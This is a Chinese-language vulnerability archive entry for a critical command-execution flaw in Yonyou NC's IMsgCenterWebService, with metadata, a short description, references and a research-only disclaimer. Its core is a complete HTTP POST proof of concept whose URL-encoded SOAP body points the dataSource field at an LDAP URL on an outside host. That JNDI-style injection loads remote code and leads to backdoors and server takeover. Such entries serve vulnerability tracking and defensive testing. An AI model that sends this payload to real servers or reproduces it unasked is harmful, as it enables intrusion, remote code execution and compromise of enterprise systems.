---
title: 用友NC IMsgCenterWebService 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行,两高一弱2025
vendor: 用友
product: 用友NC IMsgCenterWebService
published: '2025-09-05'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/VRfJNwtpGuELAlbTUcNO0X8xeswkQTeTBa_Pz6lf5xBhHSCVH2Noed43OlrAJuvL5wrsQa81uv2H5e9V0XyIDBdPc2ieuJgTYfLQ
references:
- https://cn-sec.com/archives/2217297.html
- https://cn-sec.com/archives/2212470.html
- https://github.com/Chave0v0/YONYOU-TOOL
- https://cn-sec.com/archives/2140018.html
- https://github.com/j2ekim/YonyouNC_Tip
---

# 用友NC IMsgCenterWebService 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VRfJNwtpGuELAlbTUcNO0X8xeswkQTeTBa_Pz6lf5xBhHSCVH2Noed43OlrAJuvL5wrsQa81uv2H5e9V0XyIDBdPc2ieuJgTYfLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行,两高一弱2025
- **影响产品**：用友NC IMsgCenterWebService
- **收录日期**：2025-09-05
- **PoC 状态**：Public

## 描述

用友NC是用友公司推出的面向集团企业的高端管理软件，采用J2EE架构和UAP平台开发，整合云计算、移动应用等技术，提供全球化管控、全产业链协同、动态企业建模等功能。用友nc IMsgCenterWebService 存在命令执行漏洞,攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个web服务器。

## PoC

```http
POST /uapws/soapRequest.ajax HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 625
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

ws=nc.itf.msgcenter.IMsgCenterWebService&soap=%3c%3fxml%20version%3d%221.0%22%20encoding%3d%22UTF-8%22%3f%3e%3cenv%3aEnvelope%20xmlns%3aenv%3d%22http%3a%2f%2fschemas.xmlsoap.org%2fsoap%2fenvelope%2f%22%20xmlns%3asn%3d%22http%3a%2f%2fmsgcenter.itf.nc%2fIMsgCenterWebService%22%3e%3cenv%3aHeader%2f%3e%3cenv%3aBody%3e%3csn%3auploadAttachment%3e%3cdataSource%3eldap%3a%2f%2fvanecomyhj.iyhc.eu.org%2fTest%3c%2fdataSource%3e%3cmsgtype%3e%3f%3c%2fmsgtype%3e%3cpk_sourcemsg%3e%3f%3c%2fpk_sourcemsg%3e%3cfilename%3e%3f%3c%2ffilename%3e%3cfile%3e%3f%3c%2ffile%3e%3c%2fsn%3auploadAttachment%3e%3c%2fenv%3aBody%3e%3c%2fenv%3aEnvelope%3e
```

独立文件：[`pocs/2025/2025_用友nc-imsgcenterwebservice-命令执行漏洞.http`](../../pocs/2025/2025_用友nc-imsgcenterwebservice-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://cn-sec.com/archives/2217297.html
- https://cn-sec.com/archives/2212470.html
- https://github.com/Chave0v0/YONYOU-TOOL
- https://cn-sec.com/archives/2140018.html
- https://github.com/j2ekim/YonyouNC_Tip
